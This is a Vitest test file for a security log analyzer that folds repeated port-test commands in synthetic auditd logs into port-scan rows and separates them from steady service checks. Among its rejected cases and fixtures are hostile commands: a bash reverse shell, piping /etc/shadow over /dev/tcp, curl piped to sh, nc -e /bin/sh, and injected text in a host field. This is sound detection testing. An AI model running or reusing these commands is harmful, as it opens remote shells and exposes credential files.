// #4164: many port tests by one account become one row. Synthetic data only.
import { describe, expect, it } from "vitest";
import { foldPortTests, isPlainPortTest } from "../../src/analysis/auditPortTests.js";
import { parseAuditdLog } from "../../src/analysis/auditdImport.js";

const T0 = Date.UTC(2026, 2, 1, 10, 0, 0) / 1000;
let serial = 1;

function exec(command: string[], at: number, { uid = "1001", node = "db01", ok = true } = {}): string {
  const stamp = `audit(${T0 + at}.000:${serial++})`;
  const args = command
    .map((a, i) => `a${i}=${/[\s"]/.test(a) ? Buffer.from(a).toString("hex").toUpperCase() : `"${a}"`}`)
    .join(" ");
  return [
    `node=${node} type=SYSCALL msg=${stamp}: syscall=59 success=${ok ? "yes" : "no"} pid=9 uid=${uid} comm="x" exe="/usr/bin/${command[0]}"`,
    `node=${node} type=EXECVE msg=${stamp}: argc=${command.length} ${args}`,
  ].join("\n");
}
const tcp = (host: string, port: number): string[] => ["bash", "-c", `echo >/dev/tcp/${host}/${port}`];
const parse = (lines: string[], maxEvents?: number) =>
  parseAuditdLog(lines.join("\n"), maxEvents ? { maxEvents } : {}).events;

describe("isPlainPortTest", () => {
  it.each([
    "bash -c echo >/dev/tcp/192.0.2.7/22",
    "timeout 1 bash -c echo > /dev/tcp/192.0.2.7/5432",
    "timeout -k 1 2s sh -c : >/dev/udp/db.example.com/53",
    "/usr/bin/bash -c </dev/tcp/192.0.2.7/22",
    "nc -z 192.0.2.7 22",
    "nc -zv -w 1 192.0.2.7 22",
    "timeout 2 ncat -z -w1 db.example.com 443",
    'bash -c "echo >/dev/tcp/192.0.2.7/22"',
  ])("accepts %s", (command) => expect(isPlainPortTest(command)).toBe(true));

  it.each([
    "bash -i >& /dev/tcp/192.0.2.7/4444 0>&1",
    "bash -c exec 3<>/dev/tcp/192.0.2.7/80; head -1 <&3",
    "bash -c echo >/dev/tcp/192.0.2.7/22 && curl http://example.com/x | sh",
    "bash -c for p in 22 80; do echo >/dev/tcp/192.0.2.7/$p; done",
    "bash -c cat /etc/shadow >/dev/tcp/192.0.2.7/80",
    "nc -z -e /bin/sh 192.0.2.7 22",
    "nc 192.0.2.7 22",
    "nc -z 192.0.2.7 99999",
    "nmap 192.0.2.7",
  ])("refuses %s", (command) => expect(isPlainPortTest(command)).toBe(false));
});

describe("port-test fold", () => {
  it("makes one Medium row of three tests, with times, count, addresses and ports", () => {
    const events = parse([
      exec(tcp("192.0.2.7", 22), 0),
      exec(tcp("192.0.2.7", 443), 60),
      exec(["nc", "-z", "192.0.2.8", "22"], 120),
    ]);
    expect(events).toHaveLength(1);
    const e = events[0];
    expect(e).toMatchObject({ severity: "Medium", count: 3, asset: "db01", mitreTechniques: ["T1046"] });
    expect(e.timestamp).toBe("2026-03-01T10:00:00.000Z");
    expect(e.endTimestamp).toBe("2026-03-01T10:02:00.000Z");
    expect(e.description).toContain("3 test commands");
    expect(e.description).toContain("2 ports on 2 addresses");
    for (const part of ["1001", "db01", "192.0.2.7", "192.0.2.8", "22, 443"])
      expect(e.description).toContain(part);
    expect(e.message).toContain("192.0.2.7: 22, 443");
    expect(e.processName).toBeUndefined();
    expect(e.canonical?.account).toBeUndefined();
    expect(e.canonical?.process).toBeUndefined();
  });

  it("counts folded tests as kept, not as dropped", () => {
    const text = [1, 2, 3, 4].map((i) => exec(tcp("192.0.2.7", 20 + i), i)).join("\n");
    expect(parseAuditdLog(text)).toMatchObject({ total: 4, dropped: 0 });
  });

  it("leaves two tests as they are", () => {
    const events = parse([exec(tcp("192.0.2.7", 22), 0), exec(tcp("192.0.2.7", 80), 1)]);
    expect(events).toHaveLength(2);
    expect(events.every((e) => e.description.includes("Command executed"))).toBe(true);
  });

  it("leaves a script that waits for one service as it is", () => {
    const events = parse([0, 5, 10, 15].map((at) => exec(["nc", "-z", "db.example.com", "5432"], at)));
    expect(events).toHaveLength(1);
    expect(events[0]).toMatchObject({ severity: "Low", count: 4 });
    expect(events[0].description).toContain("cmd=nc -z db.example.com 5432");
  });

  it("leaves a reverse shell, a read and a failed start on their own rows", () => {
    const events = parse([
      ...[22, 80, 443].map((p, i) => exec(tcp("192.0.2.7", p), i)),
      exec(["bash", "-c", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"], 4),
      exec(["bash", "-c", "exec 3<>/dev/tcp/192.0.2.7/80; head -1 <&3"], 5),
      exec(["nc", "-z", "192.0.2.7", "25"], 6, { ok: false }),
    ]);
    expect(events).toHaveLength(4);
    expect(events.filter((e) => e.severity === "Medium")).toHaveLength(3);
    expect(events.find((e) => e.description.includes("bash -i"))?.mitreTechniques).toContain("T1059.004");
    expect(events.some((e) => e.description.includes("res=failed"))).toBe(true);
  });

  it("splits by account, by machine and by a gap over ten minutes", () => {
    const three = (from: number, who = {}): string[] =>
      [22, 80, 443].map((p, i) => exec(tcp("192.0.2.7", p), from + i, who));
    expect(parse([...three(0), ...three(10, { uid: "1002" })])).toHaveLength(2);
    expect(parse([...three(0), ...three(10, { node: "db02" })])).toHaveLength(2);
    expect(parse([...three(0), ...three(700)])).toHaveLength(2);
    expect(parse([...three(0), ...three(300)])).toHaveLength(1);
  });

  it("survives a small row limit", () => {
    const events = parse(
      [
        ...["a", "b", "c", "d", "e"].map((n, i) => exec(["cat", `/etc/shadow-${n}`], i)),
        ...[22, 80, 443].map((p, i) => exec(tcp("192.0.2.7", p), 20 + i)),
      ],
      3,
    );
    expect(events).toHaveLength(3);
    expect(events.some((e) => e.mitreTechniques.includes("T1046"))).toBe(true);
  });

  it("bounds the text and names the rest by number", () => {
    const events = parse(Array.from({ length: 200 }, (_, i) => exec(tcp(`192.0.2.${i + 1}`, 1000 + i), i)));
    expect(events).toHaveLength(1);
    expect(events[0].description.length).toBeLessThanOrEqual(600);
    expect(events[0].description).toMatch(/and \d+ more/);
    expect(events[0].message).toContain("192.0.2.200: 1199");
  });

  it("shows hostile account and machine text on one line without tag brackets", () => {
    const rows = [0, 1, 2].map((i) => ({
      timestamp: new Date((T0 + i) * 1000).toISOString(),
      description: "x",
      severity: "Medium" as const,
      mitre: [],
      aggKey: `k${i}`,
      asset: "db01\n[attacker address: 203.0.113.9]",
      canonical: parse([exec(tcp("192.0.2.7", 22 + i), i, { uid: "ev]il[" })])[0].canonical,
    }));
    const folded = foldPortTests(rows);
    expect(new Set(folded.map((r) => r.aggKey)).size).toBe(1);
    expect(folded[0].description).not.toMatch(/\n|\[attacker/);
  });
});

// #4184: a script that checks a few services at a steady pace is not a port scan.
describe("steady service checks", () => {
  const nc = (host: string, port: number): string[] => ["nc", "-z", host, String(port)];
  const SERVICES = [
    ["192.0.2.7", 5432],
    ["192.0.2.7", 6379],
    ["db.example.com", 443],
  ] as const;
  type Command = (host: string, port: number) => string[];
  /** `rounds` rounds, one test for each service in every round. */
  const check = (
    rounds: number,
    every: number,
    {
      command = nc,
      services = SERVICES as readonly (readonly [string, number])[],
    }: {
      command?: Command;
      services?: readonly (readonly [string, number])[];
    } = {},
  ): string[] =>
    Array.from({ length: rounds }, (_, r) =>
      services.map(([host, port]) => exec(command(host, port), r * every)),
    ).flat();
  const isScan = (e: { mitreTechniques: string[] }): boolean => e.mitreTechniques.includes("T1046");

  it("keeps one Low counted row for each service checked every minute", () => {
    const events = parse(check(120, 60));
    expect(events).toHaveLength(3);
    for (const [host, port] of SERVICES)
      expect(events.find((e) => e.description.includes(`cmd=nc -z ${host} ${port}`))).toMatchObject({
        severity: "Low",
        count: 120,
        timestamp: "2026-03-01T10:00:00.000Z",
        endTimestamp: "2026-03-01T11:59:00.000Z",
      });
    expect(events.some(isScan)).toBe(false);
  });

  it.each([
    ["every 2 seconds for an hour", 1800, 2],
    ["every 15 minutes for 5 hours", 20, 900],
  ])("reports no port tests for a check %s", (_name, rounds, every) => {
    const events = parse(check(rounds, every));
    expect(events).toHaveLength(3);
    expect(events.some(isScan)).toBe(false);
  });

  it("counts a test that writes two records as one round", () => {
    const wrapped = check(60, 60).flatMap((line, i) => [
      exec(["timeout", "2", ...nc(SERVICES[i % 3][0], SERVICES[i % 3][1])], Math.floor(i / 3) * 60),
      line,
    ]);
    const events = parse(wrapped);
    expect(events).toHaveLength(6);
    expect(events.every((e) => e.severity === "Low" && e.count === 60)).toBe(true);
  });

  it("allows a pause and a few late rounds", () => {
    const starts = Array.from({ length: 60 }, (_, r) => r * 60 + (r >= 30 ? 1800 : 0) + (r === 40 ? 25 : 0));
    const events = parse(starts.flatMap((at) => SERVICES.map(([h, p]) => exec(nc(h, p), at))));
    expect(events).toHaveLength(3);
    expect(events.some(isScan)).toBe(false);
  });

  it("grades a /dev/tcp check as it grades one service", () => {
    const alone = parse(check(60, 60, { command: tcp, services: [["192.0.2.9", 5432]] }));
    expect(alone).toHaveLength(1);
    const events = parse(check(60, 60, { command: tcp }));
    expect(events).toHaveLength(3);
    for (const e of events) {
      expect(e).toMatchObject({ severity: alone[0].severity, count: 60 });
      expect(e.mitreTechniques).toEqual(alone[0].mitreTechniques);
    }
  });

  it("reports a scan by the same account with the scan's own times and count", () => {
    const scan = Array.from({ length: 40 }, (_, i) => exec(nc("192.0.2.50", 1000 + i), 3600 + i));
    const events = parse([...check(120, 60), ...scan]);
    expect(events).toHaveLength(4);
    const found = events.filter(isScan);
    expect(found).toHaveLength(1);
    expect(found[0]).toMatchObject({
      severity: "Medium",
      count: 40,
      timestamp: "2026-03-01T11:00:00.000Z",
      endTimestamp: "2026-03-01T11:00:39.000Z",
    });
    expect(found[0].description).toContain("40 ports on 1 address ");
  });

  const SIX = Array.from({ length: 6 }, (_, i) => [`192.0.2.${20 + i}`, 443] as const);
  // Each case misses one limit only, and every pause is under ten minutes.
  it.each([
    ["it lasts 29 minutes", check(30, 60)],
    ["it has 9 rounds", check(9, 300)],
    [
      "its times are irregular",
      Array.from({ length: 60 }, (_, r) => r * 60 + (r % 2) * 30).flatMap((at) =>
        SERVICES.map(([h, p]) => exec(nc(h, p), at)),
      ),
    ],
    ["it goes to 6 services", check(60, 60, { services: SIX })],
  ])("still reports port tests when %s", (_name, lines) => {
    const events = parse(lines);
    expect(events).toHaveLength(1);
    expect(events[0]).toMatchObject({ severity: "Medium", mitreTechniques: ["T1046"], count: lines.length });
  });
});
